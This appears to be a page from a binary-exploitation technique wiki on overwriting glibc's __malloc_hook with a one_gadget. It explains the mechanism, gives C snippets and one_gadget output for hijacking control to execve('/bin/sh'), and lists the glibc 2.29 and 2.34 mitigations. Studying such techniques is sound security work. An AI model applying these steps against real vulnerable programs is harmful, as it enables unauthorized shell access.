# __malloc_hook overwrite

> Overwrite glibc's `__malloc_hook` with a one_gadget so the next allocation jumps straight into an execve("/bin/sh") gadget.

## Mechanism

!!! note
    `__malloc_hook` is a global, unmangled function pointer in libc's writable
    data section. At the top of `malloc`, glibc checks it and, if non-NULL,
    calls `hook(size, caller)` instead of allocating. Like `__free_hook`, there
    is no pointer mangling or integrity check — an arbitrary write that reaches
    it gives a controlled indirect call.

Because `malloc`'s argument is a *size* (not a useful pointer), `system` is
awkward here. Instead point the hook at a **one_gadget** — a libc address that
calls `execve("/bin/sh", ...)` when its register/stack constraints hold at the
malloc call site. The parallel `__realloc_hook` (fired by `realloc`) sits just
below `__malloc_hook` and is often overwritten in the same chain (House of
Roman, etc.).

!!! warning
    **Removed in glibc 2.34** (deprecated 2.32). Also, the classic pairing
    with the **unsorted bin attack** — which wrote a `main_arena` pointer into
    a target to seed a fastbin attack toward `__malloc_hook` — was neutralized
    by a `bk` integrity check added in **glibc 2.29**. So this is a glibc
    ≤ 2.28 / ≤ 2.33 technique depending on which leg you use.

## Walkthrough

Trigger the hook without an explicit `malloc` using a huge `printf` width
(forces glibc's `vfprintf` to allocate a scratch buffer):

```c
// glibc <= 2.33
unsigned long *hook = (unsigned long *)&__malloc_hook;
*hook = libc_base + ONE_GADGET_OFFSET;   // via fastbin/tcache poison
malloc(0x10);                            // -> one_gadget() => execve("/bin/sh")
// or indirectly:
printf("%10000$c");                      // vfprintf mallocs -> hook fires
```

Older unsorted-bin-attack leg (glibc < 2.29) to land the write near the hook:

```c
// how2heap glibc_2.23/unsorted_bin_attack.c
p[1] = (unsigned long)(&target - 2);     // corrupt freed chunk's bk = target-0x10
malloc(0x410);                           // unlink writes &unsortedbin into target
```

Find the gadget:

```bash
$ one_gadget ./libc-2.27.so
0x4f2c5 execve("/bin/sh", rsp+0x40, environ)
        constraints: rsp & 0xf == 0 && rcx == NULL
```

Expected: the next allocation transfers control to the one_gadget, yielding a
shell.

## Mitigation

- **glibc ≥ 2.34** removed the hook.
- **glibc ≥ 2.29** added the unsorted-bin `bk` check, breaking the classic
  write-into-hook seeding.
- Modern targets require [exit-handler abuse](run-exit-handlers-abuse.md),
  [TLS dtor hijack](tls-dtor-list-hijack.md), or
  [FSOP](file-stream-oriented-programming.md) instead.

## References

- [Securing malloc in glibc: Why malloc hooks had to go (Red Hat Developer)](https://developers.redhat.com/articles/2021/08/25/securing-malloc-glibc-why-malloc-hooks-had-go)
- [how2heap — glibc_2.23/unsorted_bin_attack.c (shellphish)](https://github.com/shellphish/how2heap/blob/master/glibc_2.23/unsorted_bin_attack.c)
- [WWW2Exec — __malloc_hook & __free_hook (HackTricks)](https://angelica.gitbook.io/hacktricks/binary-exploitation/arbitrary-write-2-exec/aw2exec-__malloc_hook)
